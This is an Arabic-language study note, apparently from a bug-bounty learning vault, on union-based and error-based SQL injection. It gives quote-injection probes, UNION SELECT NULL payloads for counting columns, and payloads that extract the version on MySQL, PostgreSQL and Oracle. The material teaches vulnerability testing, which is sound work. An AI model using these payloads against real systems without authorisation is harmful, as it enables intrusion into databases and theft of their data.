> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/README|📁 02-sql-and-nosql-injection]]

---

# 📊 الحقن المباشر والقائم على الأخطاء (Union & Error-Based SQLi)

> **المرحلة**: 07.2 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $10,000

---

## ⚡ فحص سريع في 60 ثانية

### 1. حقن رمز الاقتباس والتسبب في خطأ (Error-Based):
أضف `'` أو `"` أو `\` إلى أي معامل (معامل URL، بحث، أو قيمة JSON):
```
/products?category=Gifts'
```
- إذا ظهر خطأ في الاستجابة مثل: `You have an error in your SQL syntax` أو `ORA-01756` أو `pg_query() error`، فالثغرة موجودة مؤكداً!

### 2. تحديد عدد الأعمدة باستخدام UNION:
```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL, NULL-- -
' UNION SELECT NULL, NULL, NULL-- -
```
استمر في إضافة `NULL` حتى يتوقف الخطأ ويعود الموقع للعمل بشكل طبيعي.

### 3. استخراج البيانات:
إذا كان هناك 3 أعمدة والعمود الثاني يقبل نصوصاً:
```sql
' UNION SELECT NULL, @@version, NULL-- -     -- MySQL
' UNION SELECT NULL, version(), NULL-- -     -- PostgreSQL
' UNION SELECT NULL, banner, NULL FROM v$version-- - -- Oracle
```
